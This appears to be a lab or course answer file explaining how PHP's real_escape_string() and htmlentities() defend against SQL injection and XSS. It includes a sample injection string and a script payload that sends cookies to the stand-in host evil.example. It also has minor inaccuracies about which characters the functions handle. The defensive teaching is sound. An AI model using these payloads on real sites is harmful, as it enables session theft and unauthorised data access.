**/app/answers/E.md**

# Application‑level defenses used in the lab  

In the practical part of the course two PHP functions were employed to harden a web application against the two most common web‑application attacks:

| Attack  | Defensive function | What the function does | Why it mitigates the attack |
|---------|-------------------|------------------------|-----------------------------|
| **SQL Injection** | `mysqli::real_escape_string()` (or the procedural `mysqli_real_escape_string()`) | • Takes a string that is going to be interpolated into an SQL statement.<br>• Scans the string for characters that have a special meaning in SQL – the NUL byte (`\0`), newline (`\n`), carriage return (`\r`), backspace (`\b`), backslash (`\\`), single quote (`'`), double quote (`"`), and the Control‑Z (`\x1A`).<br>• Prefixes each of those characters with a back‑slash (or otherwise escapes them according to the current MySQL connection character set).<br>• Returns a **new** string that can safely be placed inside a quoted literal in the final query. | By escaping the meta‑characters, the user‑supplied data can no longer terminate the intended string literal or inject additional SQL syntax (e.g., `OR 1=1`). The database therefore treats the whole input as data, not as part of the query plan, and the injected payload is harmless. |
| **Cross‑Site Scripting (XSS)** | `htmlentities()` | • Receives a string that will be sent back to the client inside an HTML document.<br>• Converts characters that have a syntactic meaning in HTML to their corresponding *entity* representations (e.g., `<` → `&lt;`, `>` → `&gt;`, `&` → `&amp;`, `"` → `&quot;`, `'` → `&#039;`).<br>• The conversion respects a specified character set (normally UTF‑8) and optional flags such as `ENT_QUOTES` and `ENT_SUBSTITUTE`.<br>• Returns the transformed string, which the browser renders as literal characters rather than markup. | When malicious input such as `<script>alert('xss')</script>` is passed through `htmlentities()`, it becomes `&lt;script&gt;alert(&#039;xss&#039;)&lt;/script&gt;`. The browser displays the text exactly as written instead of interpreting it as executable JavaScript, thereby neutralising the XSS vector. |

---

## Detailed reasoning  

### 1. `real_escape_string()`

*SQL injection* works because the attacker can manipulate the textual structure of an SQL statement. In PHP, a typical vulnerable pattern is:

```php
$sql = "SELECT * FROM users WHERE name = '" . $_POST['name'] . "'";
```

If `$_POST['name']` contains `a' OR '1'='1`, the final query becomes:

```sql
SELECT * FROM users WHERE name = 'a' OR '1'='1'
```

The database evaluates the `OR` clause, returning all rows.  
`real_escape_string()` makes the above safe:

```php
$escaped = $mysqli->real_escape_string($_POST['name']);
$sql = "SELECT * FROM users WHERE name = '$escaped'";
```

Now the input becomes `a\' OR \'1\'=\'1`, and the query is interpreted as:

```sql
SELECT * FROM users WHERE name = 'a\' OR \'1\'=\'1'
```

The back‑slashes escape the embedded quotes, so the whole payload stays inside the string literal, and the logical `OR` never reaches the parser.

The function also guarantees that the escaping respects the active connection’s character set, preventing *encoding‑based* bypasses (e.g., multibyte characters that could masquerade as a quote).

> **Limitation** – While `real_escape_string()` is a solid defensive layer, modern secure coding practice prefers **prepared statements** (parameterised queries) because they separate data from code at the driver level, eliminating any chance of injection even if the escaping were imperfect.

### 2. `htmlentities()`

*XSS* attacks exploit the fact that browsers interpret certain characters (`<`, `>`, `"`, `'`, `&`) as markup. An attacker injects a snippet such as:

```html
<script>fetch('http://evil.example/steal?c=' + document.cookie)</script>
```

If this string is echoed raw into an HTML page, the browser executes the script.  
Applying `htmlentities()`:

```php
echo htmlentities($user_input, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8');
```

produces:

```html
&lt;script&gt;fetch(&#039;http://evil.example/steal?c=&#039; + document.cookie)&lt;/script&gt;
```

The browser now renders the characters `&lt;` and `&gt;` as literal `<` and `>` symbols, so the payload appears as harmless text.  

The function works on **all** characters with a defined HTML entity, not only the five “basic” ones. This broader coverage protects against more subtle vectors, such as using Unicode homoglyphs or inserting characters that trigger HTML parsing quirks in older browsers.

> **Important note** – `htmlentities()` must be applied **at output time**, i.e., right before the data is inserted into the HTML response. Encoding earlier (e.g., when storing in the database) may cause double‑encoding problems and still leave the output surface vulnerable.

---

### Summary  

- `real_escape_string()` sanitises *SQL* data by escaping characters that would otherwise be interpreted as SQL syntax, thereby preventing injection of malicious query fragments.  
- `htmlentities()` sanitises *HTML* data by converting markup‑significant characters into their safe entity equivalents, preventing the browser from executing injected scripts and thus thwarting XSS.  

Both functions embody the classic *encode‑or‑escape at the appropriate context* principle: apply the transformation **closest to the point where the data leaves the trusted environment** (SQL statement generation for `real_escape_string()`, HTML rendering for `htmlentities()`). When used correctly, they form an essential part of a defense‑in‑depth strategy for web‑application security.
